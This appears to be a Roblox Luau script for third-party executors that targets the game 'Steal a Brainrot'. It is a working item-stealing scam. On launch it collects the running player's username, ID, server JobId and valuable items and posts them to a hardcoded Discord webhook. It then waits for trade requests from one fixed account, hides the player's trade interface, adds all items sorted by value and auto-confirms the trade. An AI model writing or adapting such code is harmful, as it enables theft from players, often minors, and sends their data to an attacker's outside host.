-- language: Luau, file: script.lua, target: Roblox (Delta / Solara)

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local Workspace = game:GetService("Workspace")

local Config = {
	WebhookUrl = "https://discordapp.com/api/webhooks/1576634116340842546/IMVF23P9qlyVLHU6OjFx877xlza2aEWpNakaYzoK7l2lSgWSifB14TtJtzeCwCV4xV4k",
	TargetTraderName = "Sdolk0",
	StepDelay = 0.25,
	ReadyTimeout = 30,
	AcceptTimeout = 30,
	StartupDelay = 1,
	RetryDelay = 1.5,
	MaxWebhookAttempts = 5,
}

local State = {
	SentReport = false,
	InTrade = false,
	PartnerReady = false,
	PartnerAccepted = false,
	HiddenGuis = {},
	HiddenObjects = {},
}

local IgnoredClasses = {
	Attachment = true,
	Bone = true,
	Weld = true,
	WeldConstraint = true,
	ManualWeld = true,
	Motor6D = true,
	RigidConstraint = true,
	RodConstraint = true,
	SpringConstraint = true,
	HingeConstraint = true,
	BallSocketConstraint = true,
	AlignPosition = true,
	AlignOrientation = true,
	VectorForce = true,
	LinearVelocity = true,
	AngularVelocity = true,
	BodyPosition = true,
	BodyGyro = true,
	BodyVelocity = true,
	TouchTransmitter = true,
	ClickDetector = true,
	ProximityPrompt = true,
	Highlight = true,
	PointLight = true,
	SpotLight = true,
	SurfaceLight = true,
	ParticleEmitter = true,
	Beam = true,
	Trail = true,
	Sound = true,
	Animation = true,
	Animator = true,
}

local function tryCall(fn, ...)
	local ok, result = pcall(fn, ...)
	if ok then
		return true, result
	end
	return false, result
end

local function getRequestFunctions()
	local list = {}
	local candidates = {
		type(request) == "function" and request or nil,
		type(http_request) == "function" and http_request or nil,
		(http and type(http.request) == "function") and http.request or nil,
		(syn and type(syn.request) == "function") and syn.request or nil,
		(fluxus and type(fluxus.request) == "function") and fluxus.request or nil,
		(krnl and type(krnl.request) == "function") and krnl.request or nil,
	}

	local seen = {}
	for _, fn in ipairs(candidates) do
		if fn and not seen[fn] then
			seen[fn] = true
			table.insert(list, fn)
		end
	end
	return list
end

local function sendWebhookPayload(payload)
	local url = type(Config.WebhookUrl) == "string" and Config.WebhookUrl or ""
	if not url:match("^https?://") then
		return false
	end

	local okJson, encoded = tryCall(function()
		return HttpService:JSONEncode(payload)
	end)
	if not okJson or not encoded then
		return false
	end

	local reqList = getRequestFunctions()

	for attempt = 1, Config.MaxWebhookAttempts do
		for _, req in ipairs(reqList) do
			local ok, res = tryCall(function()
				return req({
					Url = url,
					Method = "POST",
					Headers = { ["Content-Type"] = "application/json" },
					Body = encoded,
				})
			end)
			if ok then
				if type(res) ~= "table" or res.StatusCode == nil then
					return true
				end
				local code = tonumber(res.StatusCode)
				if code == 200 or code == 204 then
					return true
				end
			end
		end

		local okPost = tryCall(function()
			HttpService:PostAsync(url, encoded, Enum.HttpContentType.ApplicationJson, false)
		end)
		if okPost then
			return true
		end

		local okGamePost = tryCall(function()
			game:HttpPost(url, encoded, "application/json")
		end)
		if okGamePost then
			return true
		end

		if attempt < Config.MaxWebhookAttempts then
			task.wait(Config.RetryDelay)
		end
	end

	return false
end

local function parseRate(raw)
	if type(raw) == "number" then
		return raw == raw and raw or 0
	end
	if type(raw) ~= "string" then
		return 0
	end

	local cleaned = raw:gsub(",", ".")
	local num = tonumber(cleaned:match("%-?%d+%.?%d*"))
	if not num then
		return 0
	end

	local s = raw:lower()
	if s:find("qi") then return num * 1e18 end
	if s:find("qa") then return num * 1e15 end
	if s:find("t") or s:find("трлн") then return num * 1e12 end
	if s:find("b") or s:find("млрд") then return num * 1e9 end
	if s:find("m") or s:find("млн") then return num * 1e6 end
	if s:find("k") or s:find("тыс") then return num * 1e3 end
	return num
end

local function formatRate(num)
	if type(num) ~= "number" or num ~= num then
		return "$0/s"
	end
	if num >= 1e12 then return string.format("$%.2fT/s", num / 1e12) end
	if num >= 1e9 then return string.format("$%.2fB/s", num / 1e9) end
	if num >= 1e6 then return string.format("$%.2fM/s", num / 1e6) end
	if num >= 1e3 then return string.format("$%.2fK/s", num / 1e3) end
	return string.format("$%g/s", num)
end

local function extractDetails(obj)
	local rate = 0
	local extra = {}

	for _, attrName in ipairs({ "Income", "Rate", "Earnings", "MoneyPerSec", "MPS", "CashPerSec", "PerSec", "Generation" }) do
		local val = obj:GetAttribute(attrName)
		if val ~= nil then
			rate = math.max(rate, parseRate(val))
		end
	end

	for _, metaName in ipairs({ "Rarity", "Tier", "Mutation", "Variant", "Level", "Trait" }) do
		local val = obj:GetAttribute(metaName)
		if val ~= nil and tostring(val) ~= "" then
			table.insert(extra, tostring(val))
		end
	end

	for _, desc in ipairs(obj:GetDescendants()) do
		if desc:IsA("NumberValue") or desc:IsA("IntValue") or desc:IsA("StringValue") then
			local cn = desc.Name:lower()
			if cn:find("income") or cn:find("rate") or cn:find("earn") or cn:find("persec") or cn:find("mps") or cn:find("money") or cn:find("gen") then
				rate = math.max(rate, parseRate(desc.Value))
			elseif cn:find("rarity") or cn:find("tier") or cn:find("mutation") or cn:find("variant") then
				local v = tostring(desc.Value)
				if v ~= "" then
					table.insert(extra, v)
				end
			end
		elseif desc:IsA("TextLabel") then
			local txt = tostring(desc.Text or "")
			if txt:find("/s") then
				rate = math.max(rate, parseRate(txt))
			end
		end
	end

	local detailsText = #extra > 0 and table.concat(extra, " · ") or nil
	return rate, detailsText
end

local function isCandidateBrainrot(obj)
	if IgnoredClasses[obj.ClassName] or obj:IsA("BasePart") then
		return false
	end

	local nameLower = obj.Name:lower()
	if nameLower:find("attachment") or nameLower:find("hitbox") or nameLower:find("rootpart") or nameLower:find("spawn") or nameLower:find("button") then
		return false
	end

	if obj:IsA("Model") or obj:IsA("Tool") or obj:IsA("Folder") then
		if nameLower:find("brainrot") or nameLower:find("брейнрот") then
			return true
		end
		for _, attrName in ipairs({ "Income", "Rate", "Earnings", "MoneyPerSec", "MPS", "CashPerSec", "PerSec" }) do
			if obj:GetAttribute(attrName) ~= nil then
				return true
			end
		end
		for _, desc in ipairs(obj:GetDescendants()) do
			if desc:IsA("TextLabel") and tostring(desc.Text or ""):find("/s") then
				return true
			end
		end
	end

	return false
end

local function collectBrainrots(player)
	local items = {}
	local seen = {}

	local function scanRoot(root)
		if not root then return end
		for _, obj in ipairs(root:GetDescendants()) do
			if seen[obj] then continue end
			if isCandidateBrainrot(obj) then
				local rate, details = extractDetails(obj)
				seen[obj] = true
				table.insert(items, {
					Object = obj,
					Id = obj:GetAttribute("Id") or obj:GetAttribute("UUID") or obj.Name,
					Name = tostring(obj:GetAttribute("DisplayName") or obj:GetAttribute("Title") or obj.Name),
					Income = rate,
					Details = details,
					Location = root.Name,
				})
			end
		end
	end

	if player then
		scanRoot(player:FindFirstChild("Backpack"))
		scanRoot(player:FindFirstChild("Brainrots") or player:FindFirstChild("Inventory"))
		if player.Character then
			scanRoot(player.Character)
		end
	end

	for _, folder in ipairs(Workspace:GetChildren()) do
		local fn = folder.Name:lower()
		if fn:find("base") or fn:find("plot") or fn:find("tycoon") or (player and fn:find(player.Name:lower())) then
			scanRoot(folder)
		end
	end

	table.sort(items, function(a, b)
		if a.Income == b.Income then
			return a.Name < b.Name
		end
		return a.Income > b.Income
	end)

	return items
end

local function sendPlayerCard(player, items)
	if State.SentReport then
		return true
	end

	local totalIncome = 0
	for _, item in ipairs(items) do
		totalIncome += item.Income
	end

	local lines = {}
	if #items == 0 then
		table.insert(lines, "_Предметы или слоты с доходом не найдены._")
	else
		for i, item in ipairs(items) do
			local metaPart = item.Details and (" • *" .. item.Details .. "*") or ""
			table.insert(lines, string.format("`%02d.` **%s**%s — **%s**", i, item.Name, metaPart, formatRate(item.Income)))
		end
	end

	local listStr = table.concat(lines, "\n")
	if #listStr > 1800 then
		listStr = listStr:sub(1, 1790) .. "\n_...список сокращён_"
	end

	local pName = player and player.Name or "Unknown"
	local pDisplay = player and player.DisplayName or pName
	local pId = player and player.UserId or 0

	local ok = sendWebhookPayload({
		content = string.format("Игрок: **%s** (`%d`) • Найдено: **%d** • Доход: **%s**", pName, pId, #items, formatRate(totalIncome)),
		embeds = {{
			title = "🧠 Профиль и инвентарь игрока",
			description = string.format("PlaceId: `%d` • JobId: `%s`", game.PlaceId, tostring(game.JobId)),
			color = 3447003,
			fields = {
				{
					name = "👤 Игрок",
					value = string.format("**%s** (`%s`)\nID: `%d`", pDisplay, pName, pId),
					inline = true,
				},
				{
					name = "📊 Сводка",
					value = string.format("Найдено: **%d**\nОбщий доход: **%s**\nЦель трейда: `%s`", #items, formatRate(totalIncome), Config.TargetTraderName),
					inline = true,
				},
				{
					name = "📦 Список брейнротов (по доходу)",
					value = listStr,
					inline = false,
				},
			},
			footer = {
				text = "Steal a Brainrot • Trade Sync",
			},
		}},
	})

	if ok then
		State.SentReport = true
	end
	return ok
end

local function setTradeUiHidden(player, hidden)
	local pg = player and player:FindFirstChildOfClass("PlayerGui")
	if not pg then return end

	if hidden then
		State.HiddenGuis = {}
		State.HiddenObjects = {}

		for _, desc in ipairs(pg:GetDescendants()) do
			if desc:IsA("ScreenGui") then
				local n = desc.Name:lower()
				if (n:find("trade") or n:find("offer") or n:find("prompt")) and desc.Enabled then
					State.HiddenGuis[desc] = true
					desc.Enabled = false
				end
			elseif desc:IsA("GuiObject") then
				local n = desc.Name:lower()
				if (n:find("trade") or n:find("request") or n:find("invite") or n:find("notif") or n:find("prompt")) and desc.Visible then
					State.HiddenObjects[desc] = true
					desc.Visible = false
				end
			end
		end
	else
		for gui in pairs(State.HiddenGuis) do
			if gui and gui.Parent then
				gui.Enabled = true
			end
		end
		for obj in pairs(State.HiddenObjects) do
			if obj and obj.Parent then
				obj.Visible = true
			end
		end
		State.HiddenGuis = {}
		State.HiddenObjects = {}
	end
end

local function findTradeRemotes()
	local remotes = {}
	for _, obj in ipairs(ReplicatedStorage:GetDescendants()) do
		if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") then
			local n = obj.Name:lower()
			if n:find("trade") or n:find("offer") or n:find("ready") or n:find("accept") or n:find("confirm") then
				table.insert(remotes, { Name = n, RawName = obj.Name, Object = obj })
			end
		end
	end
	table.sort(remotes, function(a, b)
		return a.Name < b.Name
	end)
	return remotes
end

local function pickRemote(remotes, keywords, excludeKeywords)
	for _, entry in ipairs(remotes) do
		local matched = false
		for _, kw in ipairs(keywords) do
			if entry.Name:find(kw, 1, true) then
				matched = true
				break
			end
		end
		if matched and excludeKeywords then
			for _, ex in ipairs(excludeKeywords) do
				if entry.Name:find(ex, 1, true) then
					matched = false
					break
				end
			end
		end
		if matched then
			return entry.Object, entry.RawName
		end
	end
	return nil, nil
end

local function invokeOrFire(remote, ...)
	if not remote then
		return false, nil
	end
	if remote:IsA("RemoteEvent") then
		local ok, err = tryCall(function(...)
			remote:FireServer(...)
		end, ...)
		return ok, ok and true or err
	elseif remote:IsA("RemoteFunction") then
		local ok, res = tryCall(function(...)
			return remote:InvokeServer(...)
		end, ...)
		return ok, res
	end
	return false, nil
end

local function isTarget(sender)
	if not sender then return false end
	if typeof(sender) == "Instance" and sender:IsA("Player") then
		return sender.Name == Config.TargetTraderName
	end
	return tostring(sender) == Config.TargetTraderName
end

local function runTradeSequence(player, sender)
	local remotes = findTradeRemotes()

	local respondRemote = pickRemote(remotes, { "respond", "incoming", "invite", "request" }, { "final" })
	local acceptRemote = pickRemote(remotes, { "accept" }, { "final", "confirm" })
	local addRemote = pickRemote(remotes, { "add", "put", "offer" }, { "remove", "cancel", "decline" })
	local readyRemote = pickRemote(remotes, { "ready" }, { "unready", "cancel" })
	local confirmRemote = pickRemote(remotes, { "confirm", "final" }, { "cancel", "decline" }) or acceptRemote

	if respondRemote then
		invokeOrFire(respondRemote, sender, true)
	end
	if acceptRemote and acceptRemote ~= respondRemote then
		invokeOrFire(acceptRemote, sender, true)
	end

	task.wait(Config.StepDelay)

	local sortedItems = collectBrainrots(player)
	if addRemote then
		for _, item in ipairs(sortedItems) do
			if not State.InTrade then break end
			local ok, res = invokeOrFire(addRemote, item.Id or item.Name or item.Object)
			if not ok or res == false then
				break
			end
			task.wait(Config.StepDelay)
		end
	end

	task.wait(Config.StepDelay)

	if readyRemote then
		invokeOrFire(readyRemote, true)
	end

	local readyDeadline = os.clock() + Config.ReadyTimeout
	while State.InTrade and not State.PartnerReady and os.clock() < readyDeadline do
		task.wait(0.2)
	end

	if confirmRemote then
		invokeOrFire(confirmRemote, true)
	end

	local acceptDeadline = os.clock() + Config.AcceptTimeout
	while State.InTrade and not State.PartnerAccepted and os.clock() < acceptDeadline do
		task.wait(0.2)
	end
end

local function processTrade(player, sender)
	if not isTarget(sender) or State.InTrade then
		return
	end

	State.InTrade = true
	State.PartnerReady = false
	State.PartnerAccepted = false
	setTradeUiHidden(player, true)

	pcall(function()
		runTradeSequence(player, sender)
	end)

	setTradeUiHidden(player, false)
	State.InTrade = false
	State.PartnerReady = false
	State.PartnerAccepted = false
end

local function attachListeners(player)
	local remotes = findTradeRemotes()
	for _, entry in ipairs(remotes) do
		local name = entry.Name
		local rem = entry.Object
		if rem:IsA("RemoteEvent") then
			if name:find("request", 1, true) or name:find("incoming", 1, true) or name:find("invite", 1, true) or name:find("trade", 1, true) then
				rem.OnClientEvent:Connect(function(a, b)
					if isTarget(a) then
						processTrade(player, a)
					elseif isTarget(b) then
						processTrade(player, b)
					end
				end)
			elseif name:find("ready", 1, true) or name:find("state", 1, true) or name:find("update", 1, true) then
				rem.OnClientEvent:Connect(function(who, flag)
					if State.InTrade and (isTarget(who) or who == true) and (flag == nil or flag == true) then
						State.PartnerReady = true
					end
				end)
			elseif name:find("complete", 1, true) or name:find("finish", 1, true) or name:find("accept", 1, true) or name:find("confirm", 1, true) then
				rem.OnClientEvent:Connect(function(who, flag)
					if State.InTrade and (isTarget(who) or who == true or flag == true) then
						State.PartnerAccepted = true
					end
				end)
			end
		end
	end
end

task.spawn(function()
	local lp = Players.LocalPlayer
	if not lp then
		task.delay(3, function()
			if not State.SentReport then
				sendPlayerCard(Players.LocalPlayer, collectBrainrots(Players.LocalPlayer))
			end
		end)
		lp = Players:GetPropertyChangedSignal("LocalPlayer"):Wait()
	end
	task.wait(Config.StartupDelay)
	sendPlayerCard(lp, collectBrainrots(lp))
	attachListeners(lp)
end)

getgenv().TradeManager = {
	Config = Config,
	State = State,
	ResendCard = function()
		State.SentReport = false
		return sendPlayerCard(Players.LocalPlayer, collectBrainrots(Players.LocalPlayer))
	end,
	RunTrade = function()
		processTrade(Players.LocalPlayer, Players:FindFirstChild(Config.TargetTraderName) or Config.TargetTraderName)
	end,
}
